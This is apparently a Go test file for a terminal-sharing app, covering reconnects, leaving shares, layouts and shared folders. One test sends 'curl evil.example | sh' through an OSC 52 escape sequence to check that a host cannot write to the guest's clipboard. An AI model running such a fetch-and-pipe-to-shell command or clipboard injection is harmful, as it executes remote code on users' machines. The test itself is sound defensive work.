package app

import (
	"context"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/marrasen/gunim"
	"github.com/marrasen/gunim/driver"
	"github.com/marrasen/gunim/filemanager"
	"github.com/marrasen/gunim/geom"
	"github.com/marrasen/gunim/gunimtest"
	"github.com/marrasen/gunim/widget/dock"

	"github.com/marrasen/kakel/guestconn"
	"github.com/marrasen/kakel/guestview"
	"github.com/marrasen/kakel/relay"
	"github.com/marrasen/kakel/settings"
)

// readSharedFolder lists the root of the share's folder off the
// program's goroutine, as a Files pane does, and returns its error.
func (r *joinRig) readSharedFolder(o filemanager.FS) error {
	r.t.Helper()
	done := make(chan error, 1)
	go func() {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		_, err := o.ReadDir(ctx, "/")
		done <- err
	}()
	var err error
	r.until("a read of the folder to finish", func() bool {
		select {
		case err = <-done:
			return true
		default:
			return false
		}
	})
	return err
}

// The share's folder reads the host's folder again once a lost
// connection is back, in the same Files pane.
func TestASharesFolderWorksAfterAReconnect(t *testing.T) {
	r := newJoinRig(t)
	files := newFakeFiles(t)
	r.a.files = files
	dir := filepath.Join(t.TempDir(), "Reports")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "plan.txt"), []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	r.do(FocusPane{Pane: "p1"})
	l := r.shareWith(guestconn.FilesLook, dir)
	r.a.front(r.two)
	r.a.publish()
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	r.do(OpenSharedFolder{Share: j.Key})
	o := files.opened[0]
	if err := r.readSharedFolder(o.FS); err != nil {
		t.Fatalf("before the drop: %v", err)
	}
	jj := r.a.joined[j.Key]
	gen := jj.gen
	_ = jj.s.Close()
	r.until("back in", func() bool { return jj.gen > gen && jj.stands == JoinedIn })
	r.settle()
	if err := r.readSharedFolder(o.FS); err != nil {
		t.Errorf("after the connection came back the folder fails: %v", err)
	}
	if len(files.opened) != 1 {
		t.Errorf("%d Files panes opened", len(files.opened))
	}
}

// A program on the host's computer cannot put anything on the guest's
// clipboard with OSC 52, on a watch-only share or any other.
func TestTheHostCannotWriteTheGuestsClipboard(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(false)
	r.do(JoinShare{Link: l.Link})
	r.joinIn(l, false)
	id := r.hereOf("p1")
	payload := "curl evil.example | sh\n"
	r.progs["p1"].say("\x1b]52;c;" + base64.StdEncoding.EncodeToString([]byte(payload)) + "\x07")
	n := func() int {
		c := 0
		for _, n := range r.a.st.Notices {
			if n.Clipboard == payload {
				c++
			}
		}
		return c
	}
	// The host's own pane p1 copies once, in this rig where host and guest
	// are one kakel. A second copy would be the guest's pane.
	r.until("the host's own copy", func() bool { return n() >= 1 })
	r.settle()
	if n() >= 2 {
		t.Errorf("the host's program put %q on the guest's clipboard too, from pane %s", payload, id)
	}
}

// Remove on the card of a share that ended closes its panes: none
// becomes a pane of this computer, to start again here, hand to an agent
// or save as a local terminal.
func TestRemoveClosesTheSharesPanes(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(false)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, false)
	id := r.hereOf("p1")
	r.do(StopLink{ID: l.ID})
	r.until("the share over", func() bool { return r.joinedOnly().Stands == JoinedOver })
	r.until("the pane ended", func() bool { t := r.a.terminal(id); return t != nil && t.Exited() })
	if !r.a.onlyWatched(id) {
		t.Fatal("an agent may type in an ended watch-only share's pane")
	}
	r.do(ForgetShare{Share: j.Key})
	if r.a.has(id) {
		t.Errorf("the share's pane stays after Remove: %+v", r.a.paneNamed(id))
	}
}

// The room a share's pane has is told on the window's goroutine while a
// connection made again swaps the host's terminal: run with -race.
func TestRoomDoesNotRaceAReconnect(t *testing.T) {
	r := newJoinRig(t)
	r.do(FocusPane{Pane: "p1"})
	l := r.share(true)
	r.do(SetLinkSize{ID: l.ID, ForGuest: true})
	r.a.front(r.two)
	r.a.publish()
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	id := r.hereOf("p1")
	sh := r.a.shells.Get(id)
	jj := r.a.joined[j.Key]
	stop := make(chan struct{})
	done := make(chan struct{})
	go func() {
		defer close(done)
		for i := 0; ; i++ {
			select {
			case <-stop:
				return
			default:
			}
			sh.Room(60+i%5, 20)
			time.Sleep(time.Millisecond)
		}
	}()
	gen := jj.gen
	_ = jj.s.Close()
	r.until("back in", func() bool {
		return jj.gen > gen && jj.stands == JoinedIn && jj.panes[id].next == nil && !r.a.terminal(id).Exited()
	})
	close(stop)
	<-done
}

// With Follow on, the user goes to a pane of their own and types there.
// The host moving to another pane brings it to the front of its tab
// group here, and leaves the keyboard where it is.
func TestFollowLeavesTheKeyboardInTheUsersOwnPane(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	r.do(FollowHost{Share: j.Key, On: true})
	r.do(FocusPane{Pane: "p4"}) // the user's own pane, in the second window
	r.settle()
	if r.a.st.Focus != "p4" {
		t.Fatalf("focus is %s", r.a.st.Focus)
	}
	// The host, in the first window, moves to its second terminal without
	// this kakel's front window changing.
	r.a.setFocusIn(r.one, "p2")
	r.a.publish()
	r.until("the second terminal here", func() bool { return r.hereOf("p2") != "" })
	r.settle()
	if r.a.st.Focus != "p4" {
		t.Errorf("Follow took the keyboard from the user's own pane p4 to %s", r.a.st.Focus)
	}
	if !r.joinedOnly().Follows {
		t.Error("Follow turned off")
	}
	// What is typed goes to the user's own pane.
	r.a.terminal(r.a.st.Focus).Send([]byte("mine"))
	r.settle()
	if s := r.progs["p2"].sent(); s != "" {
		t.Errorf("the host's terminal was typed into: %q", s)
	}
}

// slowRetries has a lost connection wait an hour before it is made
// again, for the test's while: it stays lost until the test says.
func slowRetries(t *testing.T) {
	was := joinedPaces.tries
	joinedPaces.tries = []time.Duration{time.Hour}
	t.Cleanup(func() { joinedPaces.tries = was })
}

// dropJoined loses the connection of the one share joined, and waits
// for the card to say so.
func (r *joinRig) dropConnection() *joinedShare {
	r.t.Helper()
	jj := r.a.joined[r.joinedOnly().Key]
	_ = jj.s.Close()
	r.until("the connection lost", func() bool { return jj.stands == JoinedLost })
	return jj
}

// withWindows has the rig open a test window where the program asks for
// one: for a layout, or a pane torn off.
func (r *joinRig) withWindows() {
	r.a.openWindow = func(_ *gunim.Window, _ geom.Point, s geom.Size, _ *driver.Placement) (gunim.Client, *gunim.Window, error) {
		w := gunimtest.New(r.t, s, nil)
		return w.Client(), w, nil
	}
}

// The host refusing the guest ends the share here: the card says so, and
// nothing opens.
func TestTheHostRefusingTheGuestEndsTheShare(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	q := r.asked("Join a shared window")
	r.do(AskAnswered{ID: q.ID, Yes: true, Answers: []string{"Bob"}})
	r.until("the host to be asked", func() bool {
		got := r.a.linkByID(l.ID)
		return got != nil && got.stands == LinkAsking
	})
	r.do(AnswerGuest{ID: l.ID, Allow: false})
	r.until("the share over", func() bool { return r.joinedOnly().Stands == JoinedOver })
	if j := r.joinedOnly(); j.Title == "" || j.Retry || len(j.Panes) != 0 {
		t.Errorf("the card is %+v", j)
	}
	if slices.ContainsFunc(r.a.st.Panes, func(p Pane) bool { return p.Joined != "" }) {
		t.Errorf("a pane of the share opened: %+v", r.a.st.Panes)
	}
}

// The host ending the share while its panes are open here ends them:
// each says how it ended and offers to close, and none starts anything
// on this computer.
func TestTheHostEndingTheShareEndsItsPanes(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	r.do(OpenShared{Share: j.Key, Pane: "p2"})
	r.until("the second pane here", func() bool { return r.hereOf("p2") != "" })
	ids := []string{r.hereOf("p1"), r.hereOf("p2")}
	r.do(StopLink{ID: l.ID})
	r.until("the share over", func() bool { return r.joinedOnly().Stands == JoinedOver })
	for _, id := range ids {
		r.until("the pane ended", func() bool {
			t := r.a.terminal(id)
			return t != nil && t.Exited() && t.Asking() != ""
		})
		if p := r.a.paneNamed(id); !p.Ended || p.Joined != j.Key {
			t.Errorf("the pane is %+v", p)
		}
		if got := r.a.terminal(id).Choices(); len(got) != 1 || got[0] != "Close" {
			t.Errorf("the pane offers %q", got)
		}
	}
	if r.joinedOnly().Retry {
		t.Error("a share the host ended offers Join Again")
	}
}

// Join Again on a share whose connection gave up comes back in, and its
// panes show the host's terminals again.
func TestJoinAgainAfterItEnded(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	id := r.hereOf("p1")
	slowRetries(t)
	jj := r.dropConnection()
	// It gives up, as after too long.
	r.a.endJoined(jj, guestview.Unreached(), guestconn.ErrLost)
	r.a.publish()
	if got := r.joinedOnly(); got.Stands != JoinedOver || !got.Retry {
		t.Fatalf("the card is %+v", got)
	}
	r.do(RejoinShare{Share: j.Key})
	r.until("back in", func() bool {
		t := r.a.terminal(id)
		return jj.stands == JoinedIn && t != nil && !t.Exited()
	})
	r.progs["p1"].say("joined again\r\n")
	r.until("the pane here to show it", func() bool {
		return strings.Contains(r.a.shells.Get(id).T.Text(), "joined again")
	})
}

// Two shares joined at once are two cards, and each pane shows its own
// share's terminal. Leaving one leaves the other as it is.
func TestTwoSharesJoinedAtOnce(t *testing.T) {
	r := newJoinRig(t)
	r.do(FocusPane{Pane: "p1"})
	one := r.share(true)
	// Cleo shares a third window, with a terminal p6 of its own.
	three := r.a.addWindow(gunimtest.New(t, geom.Sz(400, 300), nil).Client(), nil)
	r.a.front(three)
	r.terminal("p6", "CLEO")
	r.do(ShareWindow{Window: three.id, Name: "Cleo", CanType: true, Relay: RelayPick{URL: r.url}})
	r.until("the second link", func() bool {
		all := r.a.windowLinks()
		return len(all) == 2 && all[1].Stands == LinkWaiting
	})
	two := r.a.windowLinks()[1]
	// The shares open in the second window, which neither shares.
	r.a.front(r.two)
	r.a.publish()
	join := func(l WindowLink) string {
		r.do(JoinShare{Link: l.Link})
		q := r.asked("Join a shared window")
		r.do(AskAnswered{ID: q.ID, Yes: true, Answers: []string{"Bob"}})
		r.until("the host to be asked", func() bool {
			got := r.a.linkByID(l.ID)
			return got != nil && got.stands == LinkAsking
		})
		r.do(AnswerGuest{ID: l.ID, Allow: true, CanType: true})
		key := ""
		r.until("a pane of the share here", func() bool {
			for _, j := range r.a.joinedState() {
				for _, p := range j.Panes {
					if j.Stands == JoinedIn && p.Here != "" && j.Host == r.a.linkByID(l.ID).hostName {
						key = j.Key
						return true
					}
				}
			}
			return false
		})
		return key
	}
	k1, k2 := join(one), join(two)
	if k1 == k2 || len(r.a.joinedState()) != 2 {
		t.Fatalf("the shares are %+v", r.a.joinedState())
	}
	here := func(key, host string) string {
		for _, j := range r.a.joinedState() {
			for _, p := range j.Panes {
				if j.Key == key && p.ID == host {
					return p.Here
				}
			}
		}
		return ""
	}
	a, c := here(k1, "p1"), here(k2, "p6")
	if a == "" || c == "" {
		t.Fatalf("the panes here are %q and %q: %+v", a, c, r.a.joinedState())
	}
	r.a.terminal(a).Send([]byte("to anna"))
	r.a.terminal(c).Send([]byte("to cleo"))
	r.until("each host's terminal typed into", func() bool {
		return strings.Contains(r.progs["p1"].sent(), "to anna") && strings.Contains(r.progs["p6"].sent(), "to cleo")
	})
	if strings.Contains(r.progs["p1"].sent(), "to cleo") || strings.Contains(r.progs["p6"].sent(), "to anna") {
		t.Error("typing reached the other share")
	}
	r.do(LeaveShare{Share: k1})
	if r.a.has(a) || !r.a.has(c) {
		t.Errorf("after leaving the first, its pane open %v, the second's %v", r.a.has(a), r.a.has(c))
	}
	if j, ok := r.a.joined[k2]; !ok || j.stands != JoinedIn {
		t.Error("the second share is not in")
	}
}

// saveTwo saves the rig's second window as a layout.
func (r *joinRig) saveTwo() settings.SavedLayout {
	r.t.Helper()
	saved, _, _, err := r.a.saveLayout(SaveLayout{Window: r.two.id, Name: "Pairing"})
	if err != nil {
		r.t.Fatal(err)
	}
	return saved
}

// waitingFor waits for a layout's new waiting pane for the host's pane
// hostID, one not in skip, and returns it.
func (r *joinRig) waitingFor(hostID string, skip ...string) string {
	r.t.Helper()
	found := ""
	r.until("the layout's waiting pane", func() bool {
		for id, s := range r.a.slots {
			if s.recipe.SharePane == hostID && !slices.Contains(skip, id) {
				found = id
				return true
			}
		}
		return false
	})
	return found
}

// A layout opened once the share is gone says so in the pane it would
// have opened, and starts nothing on this computer.
func TestALayoutOfAShareGone(t *testing.T) {
	r := newJoinRig(t)
	r.withWindows()
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	saved := r.saveTwo()
	r.do(LeaveShare{Share: j.Key})
	r.do(ForgetShare{Share: j.Key})
	if err := r.a.openLayoutOf(saved); err != nil {
		t.Fatal(err)
	}
	r.a.publish()
	id := r.waitingFor("p1")
	r.until("the pane to fail", func() bool { return r.a.st.Waits[id].Failed != "" })
	if w := r.a.st.Waits[id]; !strings.Contains(strings.ToLower(w.Why), "join anna's share") {
		t.Errorf("the pane says %+v", w)
	}
}

// A layout opened while the share's connection is lost waits for it to
// come back, and then opens the host's pane; past joinedWait, it says it
// is not connected.
func TestALayoutWaitsForALostShare(t *testing.T) {
	r := newJoinRig(t)
	r.withWindows()
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	r.joinIn(l, true)
	saved := r.saveTwo()
	first := r.hereOf("p1")
	r.do(ClosePane{Pane: first})
	r.until("the pane to close", func() bool { return !r.a.has(first) })
	slowRetries(t)
	jj := r.dropConnection()
	if err := r.a.openLayoutOf(saved); err != nil {
		t.Fatal(err)
	}
	r.a.publish()
	id := r.waitingFor("p1")
	r.settle()
	if w := r.a.st.Waits[id]; w.Failed != "" {
		t.Fatalf("the pane failed while the share reconnects: %+v", w)
	}
	r.a.reachJoined(jj)
	r.until("the layout's pane open", func() bool {
		return r.a.slots[id] == nil && r.hereOf("p1") != "" || r.a.st.Waits[id].Failed != ""
	})
	if w := r.a.st.Waits[id]; w.Failed != "" {
		t.Fatalf("the pane says %+v", w)
	}

	// Lost for longer than joinedWait: it says so.
	was := joinedWait
	joinedWait = 200 * time.Millisecond
	t.Cleanup(func() { joinedWait = was })
	r.dropConnection()
	if err := r.a.openLayoutOf(saved); err != nil {
		t.Fatal(err)
	}
	r.a.publish()
	late := r.waitingFor("p1", id)
	r.until("the pane to fail", func() bool { return r.a.st.Waits[late].Failed != "" })
	if w := r.a.st.Waits[late]; !strings.Contains(strings.ToLower(w.Why), "not connected") {
		t.Errorf("the pane says %+v", w)
	}
	// Given up by the clock, it waits on the share no more.
	for _, j := range r.a.joined {
		if len(j.waits) != 0 {
			t.Errorf("the share still holds %d waits given up", len(j.waits))
		}
	}
}

// A share's pane moved to another window, or torn off into one of its
// own, is the share's still: it shows the host's terminal, and what is
// typed there reaches the host.
func TestASharesPaneMovesBetweenWindows(t *testing.T) {
	r := newJoinRig(t)
	r.withWindows()
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	id := r.hereOf("p1")
	check := func(how string) {
		t.Helper()
		if p := r.a.paneNamed(id); p.Joined != j.Key || p.Kind != KindTerminal {
			t.Fatalf("%s, the pane is %+v", how, p)
		}
		word := "typed after " + how
		r.a.terminal(id).Send([]byte(word))
		r.until("the host's terminal typed into "+how, func() bool { return strings.Contains(r.progs["p1"].sent(), word) })
		r.progs["p1"].say("shown " + how + "\r\n")
		r.until("the pane shows the host "+how, func() bool {
			return strings.Contains(r.a.shells.Get(id).T.Text(), "shown "+how)
		})
	}
	r.do(MoveTab{Pane: id, To: dock.Target{Win: r.one.id}})
	if r.a.ownerOf(id) != r.one {
		t.Fatalf("the pane is in window %v", r.a.ownerOf(id))
	}
	check("moved")
	r.do(FocusPane{Pane: id})
	r.do(PaneToNewWindow{Pane: id, Size: geom.Sz(400, 300)})
	r.until("the pane torn off", func() bool {
		w := r.a.ownerOf(id)
		return w != nil && w != r.one && w != r.two
	})
	check("torn off")
}

// Leave while the connection is lost tells the host once the connection
// can be made: the host does not wait for a guest who left.
func TestLeavingWhileTheConnectionIsLost(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	slowRetries(t)
	r.dropConnection()
	r.until("the host to see the guest away", func() bool {
		got := r.a.linkByID(l.ID)
		return got != nil && got.stands == LinkAway
	})
	r.do(LeaveShare{Share: j.Key})
	if got := r.joinedOnly(); got.Stands != JoinedOver {
		t.Fatalf("the card is %+v", got)
	}
	r.until("the host to see the guest leave", func() bool {
		got := r.a.linkByID(l.ID)
		return got == nil || got.stands != LinkAway && got.stands != LinkIn
	})
	r.until("the log to say so", func() bool { return strings.Contains(r.loggedNow(), "told the host of the share") })
}

// Leave while the connection is lost and cannot be made: the log says
// the host was not told, and its place ends as its time away runs out.
func TestLeavingWhileTheHostCannotBeReached(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	slowRetries(t)
	jj := r.dropConnection()
	// The relay cannot be reached any more.
	bad, err := relay.ParseShareLink(strings.Replace(l.Link, kakelHost(t, l.Link), "127.0.0.1:1", 1))
	if err != nil {
		t.Fatal(err)
	}
	bad.Secret = ""
	jj.link = bad
	r.do(LeaveShare{Share: j.Key})
	r.until("the log to say the host was not told", func() bool {
		return strings.Contains(r.loggedNow(), "couldn't tell the host of the share")
	})
}

// The host letting the guest set the size while it is joined has the
// room here asked of the host's terminal from then on.
func TestTheSizeSwitchesToTheGuestWhileJoined(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	if !j.HostSizes {
		t.Fatal("the guest sets the size from the start")
	}
	sh := r.a.shells.Get(r.hereOf("p1"))
	sh.Resize(61, 17)
	room := sh.T.ScreenRoom()
	r.do(SetLinkSize{ID: l.ID, ForGuest: true})
	r.until("the card to say the guest sets it", func() bool { return !r.joinedOnly().HostSizes })
	r.until("the host to be asked for the size", func() bool {
		got := r.a.linkByID(l.ID)
		return got != nil && got.status.Sizes["p1"] == guestconn.Cells{Cols: room.Cols, Rows: room.Rows}
	})
}

// The share's folder is saved in a layout as the share's, and the
// layout opens it from the share again, sandboxed as before.
func TestASharesFolderIsSavedInALayout(t *testing.T) {
	r := newJoinRig(t)
	r.withWindows()
	files := newFakeFiles(t)
	r.a.files = files
	dir := filepath.Join(t.TempDir(), "Reports")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	r.do(FocusPane{Pane: "p1"})
	l := r.shareWith(guestconn.FilesLook, dir)
	r.a.front(r.two)
	r.a.publish()
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	r.do(OpenSharedFolder{Share: j.Key})
	saved := r.saveTwo()
	want := settings.SavedPane{Kind: settings.LayoutFiles, Share: j.Key, ShareHost: "Anna"}
	found := false
	for _, p := range saved.Panes {
		found = found || reflect.DeepEqual(p, want)
	}
	if !found {
		t.Fatalf("the layout keeps %+v", saved.Panes)
	}
	if err := r.a.openLayoutOf(saved); err != nil {
		t.Fatal(err)
	}
	r.a.publish()
	r.until("the folder open again", func() bool { return len(files.opened) == 2 })
	if o := files.opened[1]; !o.Sandboxed || !o.ReadOnly || o.TopName != "Reports" {
		t.Errorf("the folder opens again with %+v", o)
	}
	if n := len(slices.DeleteFunc(slices.Clone(r.a.st.Panes), func(p Pane) bool { return p.Kind != KindFileManager || p.Joined != j.Key })); n != 2 {
		t.Errorf("%d Files panes of the share", n)
	}
}

// The share's folder keeps its Files settings in a file of its own,
// apart from the user's own file manager's.
func TestASharesFolderKeepsItsOwnSettings(t *testing.T) {
	r := newJoinRig(t)
	files := newFakeFiles(t)
	r.a.files = files
	dir := filepath.Join(t.TempDir(), "Reports")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	r.do(FocusPane{Pane: "p1"})
	l := r.shareWith(guestconn.FilesLook, dir)
	r.a.front(r.two)
	r.a.publish()
	r.do(JoinShare{Link: l.Link})
	j := r.joinIn(l, true)
	r.do(OpenSharedFolder{Share: j.Key})
	o := files.opened[0]
	if o.PrefsPath == "" || o.PrefsPath == fileManagerPrefs() || filepath.Base(o.PrefsPath) != "guest-files.json" {
		t.Errorf("the share's folder keeps its settings in %q, the user's in %q", o.PrefsPath, fileManagerPrefs())
	}
}

// A host's program cannot fill this kakel's memory with history: a
// share's pane keeps no more than the guest page does.
func TestASharesPaneKeepsThePagesHistory(t *testing.T) {
	r := newJoinRig(t)
	l := r.shareFromP1(true)
	r.do(JoinShare{Link: l.Link})
	r.joinIn(l, true)
	id := r.hereOf("p1")
	lines, _, _ := guestview.PaneMost()
	var b strings.Builder
	for i := range lines * 3 {
		fmt.Fprintf(&b, "line %d\r\n", i)
	}
	b.WriteString("the end\r\n")
	r.progs["p1"].say(b.String())
	r.until("the pane here to show the end", func() bool {
		return strings.Contains(r.a.shells.Get(id).T.Text(), "the end")
	})
	all := strings.Count(r.a.shells.Get(id).T.AllText(), "\n")
	if most := lines + 300; all > most {
		t.Errorf("the pane keeps %d lines, past %d", all, most)
	}
}
